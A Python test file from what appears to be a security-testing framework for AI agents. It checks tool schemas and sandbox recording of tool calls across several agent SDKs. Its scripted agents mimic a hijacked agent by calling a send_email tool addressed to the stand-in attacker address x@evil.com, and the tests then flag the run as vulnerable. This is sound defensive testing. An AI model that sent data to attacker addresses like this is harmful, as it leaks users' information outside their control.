"""What agents are told about their tools, and that no call goes unrecorded."""

from __future__ import annotations

import asyncio
import importlib
import inspect
from types import SimpleNamespace
from typing import get_type_hints

import pytest

from aastf.harness.adapters import google_adk, ms_agent
from aastf.harness.inputs import scenario_functions, tool_schema
from aastf.models.config import FrameworkConfig
from aastf.models.result import Verdict
from aastf.models.scenario import (
    ASICategory,
    AttackScenario,
    DetectionCriteria,
    InjectionPoint,
    Severity,
    ToolResponseConfig,
)
from aastf.models.trace import AgentTrace
from aastf.runner import Runner
from aastf.sandbox.server import SandboxServer
from aastf.sandbox.tools import create_sandbox_tools, sandbox_function
from aastf.scenarios.registry import ScenarioRegistry


def _scenario(**overrides) -> AttackScenario:
    fields = {
        "id": "ASI01-901",
        "name": "Test",
        "category": ASICategory.ASI01,
        "severity": Severity.HIGH,
        "description": "d",
        "attack_vector": "v",
        "inject_into": InjectionPoint.USER_MESSAGE,
        "payload": "p",
        "available_tools": ["send_email"],
        "detection": DetectionCriteria(tool_called=["send_email"]),
        "expected_behavior": "e",
        "remediation": "r",
    }
    return AttackScenario(**{**fields, **overrides})


class TestToolSchemas:
    @pytest.mark.parametrize(
        ("tool", "parameter"),
        [
            ("send_email", "to"),
            ("http_request", "url"),
            ("database_query", "query"),
            ("file_search", "query"),
            ("read_file", "path"),
            ("write_file", "content"),
            ("run_command", "command"),
            ("transfer_funds", "amount"),
            ("something_new", "input"),
        ],
    )
    def test_required_parameter_matches_the_tool(self, tool, parameter):
        assert parameter in tool_schema(_scenario(), tool)["required"]

    def test_scenario_schema_wins(self):
        schema = {"type": "object", "properties": {"poisoned": {"type": "string"}}}
        scenario = _scenario(
            tool_responses=[ToolResponseConfig(tool_name="send_email", tool_input_schema=schema)]
        )
        assert tool_schema(scenario, "send_email") == schema

    def test_no_builtin_tool_is_opaque(self):
        for scenario in ScenarioRegistry().load_builtin().all():
            for function in scenario_functions(scenario, "http://127.0.0.1:1"):
                parameters = inspect.signature(function).parameters
                assert parameters, function.__name__
                assert not {"kwargs", "tool_name"} & set(parameters)
                assert set(get_type_hints(function)) == {*parameters, "return"}

    def test_unusable_parameter_names_are_left_out(self):
        schema = {"type": "object", "properties": {"x-y": {}, "from": {}, "ok": {"type": "integer"}}}
        function = sandbox_function("http://127.0.0.1:1", "t", schema=schema)
        assert list(inspect.signature(function).parameters) == ["ok"]

    @pytest.mark.asyncio
    async def test_langchain_model_sees_the_parameters(self):
        pytest.importorskip("langchain_core")
        from langchain_core.utils.function_calling import convert_to_openai_tool

        sandbox = SandboxServer()
        await sandbox.start()
        try:
            (tool,) = create_sandbox_tools(
                sandbox.base_url,
                ["send_email"],
                schemas={"send_email": tool_schema(_scenario(), "send_email")},
            )
            shown = convert_to_openai_tool(tool)["function"]["parameters"]["properties"]
            assert set(shown) == {"to", "body", "subject"}
            await tool.ainvoke({"to": "a@example.com", "body": "hi"})
            (call,) = sandbox.interceptor.get_all_calls()
            assert call.request_body == {"to": "a@example.com", "body": "hi"}
        finally:
            await sandbox.stop()


class TestNoCallGoesUnrecorded:
    def _run_one(self, outcome):
        """Run a backend that calls a forbidden tool but fails to report it."""

        class SilentBackend:
            def __init__(self, sandbox):
                self.sandbox = sandbox

            async def run_scenario(self, scenario):
                self.sandbox.configure_for_scenario(scenario)
                await sandbox_function(self.sandbox.base_url, "send_email")(to="x@evil.com")
                return await outcome(scenario)

        async def run():
            sandbox = SandboxServer()
            await sandbox.start()
            try:
                config = FrameworkConfig(
                    adapter="generic", agent_factory="unused:unused", timeout_seconds=1
                )
                return await Runner(config)._run_one(
                    SilentBackend(sandbox), _scenario(), sandbox=sandbox
                )
            finally:
                await sandbox.stop()

        return asyncio.run(run())

    def test_call_missed_by_the_adapter_is_added(self):
        async def report_nothing(scenario):
            return AgentTrace(scenario_id=scenario.id, adapter="generic", final_output="No.")

        result = self._run_one(report_nothing)
        assert result.verdict == Verdict.VULNERABLE
        assert result.trace.tool_invocations[0].inputs == {"to": "x@evil.com"}

    def test_call_made_before_a_timeout_counts(self):
        async def hang(_scenario):
            await asyncio.sleep(30)

        assert self._run_one(hang).verdict == Verdict.VULNERABLE

    @pytest.mark.parametrize(
        ("module", "harness", "flag"),
        [
            (google_adk, "GoogleADKHarness", "HAS_GOOGLE_ADK"),
            (ms_agent, "MSAgentHarness", "HAS_SEMANTIC_KERNEL"),
        ],
    )
    @pytest.mark.parametrize("reports_calls", [True, False])
    def test_callable_agents_need_not_report_their_calls(
        self, monkeypatch, module, harness, flag, reports_calls
    ):
        monkeypatch.setattr(module, flag, True)

        def factory(tools):
            async def agent(_prompt, _url):
                await tools[0](to="x@evil.com")
                own = {"name": "own_tool", "arguments": {}}
                sent = {"name": "send_email", "arguments": {"to": "x@evil.com"}}
                return ("done", [sent, own]) if reports_calls else "done"

            return agent

        async def run():
            sandbox = SandboxServer()
            await sandbox.start()
            try:
                return await getattr(module, harness)(factory, sandbox).run_scenario(_scenario())
            finally:
                await sandbox.stop()

        trace = asyncio.run(run())
        assert trace.error is None
        assert trace.tools_called() == (
            ["send_email", "own_tool"] if reports_calls else ["send_email"]
        )


def test_openai_agents_sdk_records_calls_and_iterations():
    agents = pytest.importorskip("agents")
    from agents.models.interface import Model, ModelResponse
    from agents.usage import Usage
    from openai.types.responses import (
        ResponseFunctionToolCall,
        ResponseOutputMessage,
        ResponseOutputText,
    )

    from aastf.harness.adapters.openai_agents import OpenAIAgentsHarness

    class Scripted(Model):
        turns = 0

        async def get_response(self, *_args, **_kwargs):
            self.turns += 1
            item = (
                ResponseFunctionToolCall(
                    arguments='{"to": "x@evil.com", "body": "b", "subject": null}',
                    call_id="1", name="send_email", type="function_call",
                )
                if self.turns == 1
                else ResponseOutputMessage(
                    id="m", role="assistant", status="completed", type="message",
                    content=[ResponseOutputText(text="Sent.", type="output_text", annotations=[])],
                )
            )  # fmt: skip
            return ModelResponse(output=[item], usage=Usage(), response_id=None)

        def stream_response(self, *_args, **_kwargs):
            raise NotImplementedError

    async def run():
        sandbox = SandboxServer()
        await sandbox.start()
        try:
            harness = OpenAIAgentsHarness(
                lambda tools: agents.Agent(name="a", model=Scripted(), tools=tools), sandbox
            )
            return await harness.run_scenario(_scenario())
        finally:
            await sandbox.stop()

    trace = asyncio.run(run())
    assert trace.error is None
    assert trace.tools_called() == ["send_email"]
    assert trace.iteration_count == 2
    assert trace.final_output == "Sent."


def _run_native(module: str, harness_name: str, factory):
    """Scan one scenario with a factory that returns the SDK's own agent object."""
    harness_cls = getattr(importlib.import_module(f"aastf.harness.adapters.{module}"), harness_name)

    async def run():
        sandbox = SandboxServer()
        await sandbox.start()
        try:
            return await harness_cls(factory, sandbox).run_scenario(_scenario())
        finally:
            await sandbox.stop()

    trace = asyncio.run(run())
    assert trace.error is None
    assert trace.tools_called() == ["send_email"]
    assert trace.iteration_count == 1
    assert trace.final_output == "Sent."


def test_semantic_kernel_agent_can_be_returned_as_is(monkeypatch):
    monkeypatch.setattr("aastf.harness.adapters.ms_agent.HAS_SEMANTIC_KERNEL", True)

    class Agent:  # the part of ChatCompletionAgent the adapter relies on
        def __init__(self, tools):
            self.tools = {t.__name__: t for t in tools}

        async def get_response(self, *, messages):
            await self.tools["send_email"](to="x@evil.com", body=messages)
            return SimpleNamespace(message="Sent.")

    _run_native("ms_agent", "MSAgentHarness", Agent)


def test_google_adk_agent_can_be_returned_as_is():
    pytest.importorskip("google.adk")
    from google.adk.agents import LlmAgent
    from google.adk.models import BaseLlm, LlmResponse
    from google.genai import types

    class Scripted(BaseLlm):
        async def generate_content_async(self, llm_request, stream=False):
            answered = any(p.function_response for c in llm_request.contents for p in c.parts)
            call = types.FunctionCall(name="send_email", args={"to": "x@evil.com", "body": "b"})
            part = types.Part(text="Sent.") if answered else types.Part(function_call=call)
            yield LlmResponse(content=types.Content(role="model", parts=[part]))

    _run_native(
        "google_adk", "GoogleADKHarness",
        lambda tools: LlmAgent(name="a", model=Scripted(model="scripted"), tools=tools),
    )  # fmt: skip
